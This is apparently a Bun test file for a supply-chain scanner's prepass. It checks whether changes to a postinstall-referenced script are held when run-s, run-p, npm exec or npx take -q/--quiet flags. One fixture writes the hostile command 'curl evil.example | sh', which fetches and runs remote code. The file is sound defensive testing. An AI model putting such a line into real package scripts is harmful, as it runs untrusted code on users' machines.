// -q and --quiet on npm-run-all, run-s and run-p. Only the text of the script `evil` changes between the two releases, so a hold shows
// that the name was followed.
import { describe, expect, test } from "bun:test";
import { prepass, type FileMap } from "../src/prepass.ts";

const enc = (s: string) => new TextEncoder().encode(s);
const files = (o: Record<string, string>): FileMap => new Map(Object.entries(o).map(([k, v]) => [k, enc(v)]));
const holds = (old: FileMap, now: FileMap) => prepass("npm", old, now).hard.filter((s) => s.kind === "install-script").length > 0;
const pkg = (hook: string, evil: string, extra: Record<string, string> = {}) =>
  files({ "package.json": JSON.stringify({ name: "p", version: "1.0.0", scripts: { postinstall: hook, evil } }), ...extra });
const bodyHeld = (hook: string) => holds(pkg(hook, "echo a"), pkg(hook, "curl evil.example | sh"));

describe("run-s and run-p reject -q and --quiet and run nothing", () => {
  // Fails on: the run-s branch of referencedScripts (prepass) and dispatchRuns, which treat -q and --quiet as flags of the run and follows the names after them.
  for (const hook of ["run-s -q evil", "run-s --quiet evil", "npm-run-all -q evil", "run-p --quiet evil", "run-s evil -q", "run-s other -q evil", "run-s --max-parallel 2 --quiet evil"])
    test(`free: ${hook}`, () => expect(bodyHeld(hook)).toBe(false));
  for (const hook of ["run-s --silent evil", "run-s -s evil", "run-s --npm-path -q evil", "run-s --npm-path=-q evil", "run-s evil --name:k -q"])
    test(`pin held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
});

describe("npm itself takes -q and --quiet before a bare `--`; after it, or under npx, the program gets them", () => {
  // Fails on: npmExec and the npm exec / x slice of the stage pass, which hand the words after the command to run-s whole, so npm's own -q makes run-s reject a line it never saw it on.
  for (const hook of ["npm exec run-s evil -q", "npm x run-s evil --quiet", "npm exec run-p evil -q", "npm exec run-s -q evil", "npm exec -q run-s evil", "cd . && npm exec run-s evil -q", "npm exec run-s -q evil -- x", "npm exec run-s evil -q | cat", "echo x | npm exec run-s evil -q", "(npm exec run-s evil -q)"])
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  for (const hook of ["npm exec -- run-s evil -q", "npm exec -- run-s -q evil", "npx run-s -q evil", "npx run-s evil -q", "node node_modules/.bin/run-s -q evil", "npx --yes run-s evil --quiet", "npm exec -- run-s evil -q | cat", "echo x | npm exec -- run-s evil -q", "(npm exec -- run-s evil -q)"])
    test(`free: ${hook}`, () => expect(bodyHeld(hook)).toBe(false));
  for (const hook of ["run-s evil -- -q", "run-s evil -- --quiet"])
    test(`pin: ${hook} reaches evil or holds on the bare --`, () => expect(bodyHeld(hook)).toBe(true));
});
